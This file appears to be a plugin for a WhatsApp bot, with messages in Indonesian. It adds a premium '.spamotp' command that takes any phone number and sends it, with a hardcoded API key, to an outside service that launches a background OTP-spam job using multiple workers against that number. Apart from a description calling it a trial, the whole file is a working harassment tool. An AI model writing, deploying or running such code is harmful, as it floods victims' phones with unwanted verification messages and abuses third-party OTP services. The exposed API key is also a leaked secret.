const BASE_URL = "https://api.aldoxd.com";
const DEFAULT_API_KEY = "aldo_f4042d29b7cbfc1ec1047c8e8ec7c064dad2";
const COOLDOWN_MS = 120_000;
const cooldown = new Map();

export const config = {
  name: "spamotp",
  alias: ["spamotp", "testotp"],
  category: "premium",
  description: "Uji coba trigger WhatsApp spam OTP via API (background)",
  usage: ".spamotp <nomor>",
  cooldown: 120,
  premium: true,
  owner: false,
  group: false,
  private: false,
};

function normalizePhone(nomor) {
  return String(nomor ?? "").replace(/\D/g, "");
}

async function triggerspam(nomor) {
  const url = new URL("/api/whatsapp/spam", BASE_URL);
  url.searchParams.set("nomor", nomor);
  url.searchParams.set("apikey", process.env.ALDOXD_API_KEY || DEFAULT_API_KEY);

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 20_000);

  try {
    const res = await fetch(url, {
      method: "GET",
      headers: { Accept: "application/json" },
      signal: controller.signal,
    });
    const data = await res.json().catch(() => null);
    if (!res.ok || data?.status === false) {
      throw new Error(data?.result?.message || data?.message || `HTTP ${res.status}`);
    }
    return data;
  } finally {
    clearTimeout(timer);
  }
}

export async function run(m, ctx = {}) {
  const conn = ctx.conn || ctx.sock || m.conn;
  const rawText = ctx.text ?? m.text ?? "";
  const usedPrefix = ctx.usedPrefix || ".";
  const cmd = ctx.command || config.name;

  const target = normalizePhone(rawText || "6285123456785");
  if (!target || target.length < 10) {
    const msg = `Contoh: ${usedPrefix}${cmd} 6285123456785`;
    return m.reply ? m.reply(msg) : conn?.sendMessage?.(m.chat, { text: msg }, { quoted: m });
  }

  const sender = m.sender || m.key?.participant || m.chat;
  const sisa = COOLDOWN_MS - (Date.now() - (cooldown.get(sender) || 0));
  if (sisa > 0) {
    const msg = `Tunggu ${Math.ceil(sisa / 1000)} detik sebelum coba lagi.`;
    return m.reply ? m.reply(msg) : conn?.sendMessage?.(m.chat, { text: msg }, { quoted: m });
  }

  cooldown.set(sender, Date.now());

  const waitText = `Mengirim job spam ke *${target}* (proses background)...`;
  if (m.reply) await m.reply(waitText);
  else if (conn?.sendMessage) await conn.sendMessage(m.chat, { text: waitText }, { quoted: m });

  try {
    const res = await triggerspam(target);
    const info = res?.result || {};
    const out = [
      "*spam Diterima*",
      `• Target: ${info.target || target}`,
      `• Workers: ${info.workers ?? "-"}`,
      `• Status: ${info.message || "Diproses di background."}`,
    ].join("\n");

    if (conn?.sendMessage) {
      await conn.sendMessage(m.chat, { text: out }, { quoted: m });
    } else if (m.reply) {
      await m.reply(out);
    }
  } catch (err) {
    cooldown.delete(sender);
    const errText = `Gagal: ${err.message}`;
    if (m.reply) await m.reply(errText);
    else if (conn?.sendMessage) await conn.sendMessage(m.chat, { text: errText }, { quoted: m });
  }
}

export default {
  config,
  run,
  handler: run,
};